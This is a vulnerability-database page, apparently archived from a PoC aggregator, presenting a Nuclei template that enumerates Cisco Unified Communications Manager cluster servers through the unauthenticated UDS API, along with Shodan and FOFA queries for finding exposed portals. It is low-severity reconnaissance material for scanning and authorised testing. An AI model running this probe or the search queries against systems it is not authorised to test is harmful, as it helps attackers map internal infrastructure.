---
title: 'cisco-ucm-cluster-enum: Cisco Unified Communications Manager - Cluster Enumeration'
cve: ''
severity: 低危
type: ''
vendor: cisco
product: Cisco Unified Communications Manager
published: '2026-02-03'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-ucm-cluster-enum.yaml
biupoc_url: https://poc.biu.life/ti/jFZ0ppomCmbL_u5c5vaJirJByxaR0F9slGFj-yaH8qOouItcOUZVIIPs8TZZmNDGs92jK1uoLFVv2wMnQ9ukgrrlm3IiPXK_MPA8S1ph0t6L7jl48MpE8AOwmNqhoYg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-ucm-cluster-enum.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://cve.imfht.com/poc_detail/c0cd3bc9826ede1010f491e6efadbd2c1154a49a
---

# cisco-ucm-cluster-enum: Cisco Unified Communications Manager - Cluster Enumeration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jFZ0ppomCmbL_u5c5vaJirJByxaR0F9slGFj-yaH8qOouItcOUZVIIPs8TZZmNDGs92jK1uoLFVv2wMnQ9ukgrrlm3IiPXK_MPA8S1ph0t6L7jl48MpE8AOwmNqhoYg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Cisco Unified Communications Manager
- **收录日期**：2026-02-03
- **PoC 状态**：Public

## 描述

Enumerated Cisco UCM cluster nodes (servers) using the unauthenticated UDS API (XML), allowing identification of backend servers without authentication.

## PoC

```yaml
id: cisco-ucm-cluster-enum

info:
  name: Cisco Unified Communications Manager - Cluster Enumeration
  author: Morgan Robertson
  severity: low
  description: |
    Enumerated Cisco UCM cluster nodes (servers) using the unauthenticated UDS API (XML), allowing identification of backend servers without authentication.
  reference:
    - https://developer.cisco.com/site/user-data-services/develop-and-test/api-reference/#servers
  metadata:
    verified: true
    product: unified_communications_manager
    vendor: cisco
    shodan-query: http.title:"Unified Communications Self Care Portal"
    fofa-query: title="Unified Communications Self Care Portal"
  tags: cisco,ucm,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cucm-uds/servers"

    headers:
      Accept: application/xml

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - "text/xml"
          - "application/xml"
        condition: or

      - type: word
        part: body
        words:
          - '<servers uri'
          - '<server>'
        condition: and

    extractors:
      - type: xpath
        name: cluster_nodes
        xpath:
          - "/servers/server"
# digest: 4a0a0047304502210083fa0eb2b5d188720caacb79daa30888251a535be4f2ffd7b8a9b7be1af32eef02201c62bf87857fbe2fc94fa9e4f3d6ee197d5e771436898bd3911755a50f6ae76a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_cisco-ucm-cluster-enum-cisco-unified-communications-manager-cluster-enumeration.yaml`](../../pocs/2026/2026_cisco-ucm-cluster-enum-cisco-unified-communications-manager-cluster-enumeration.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-ucm-cluster-enum.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://cve.imfht.com/poc_detail/c0cd3bc9826ede1010f491e6efadbd2c1154a49a
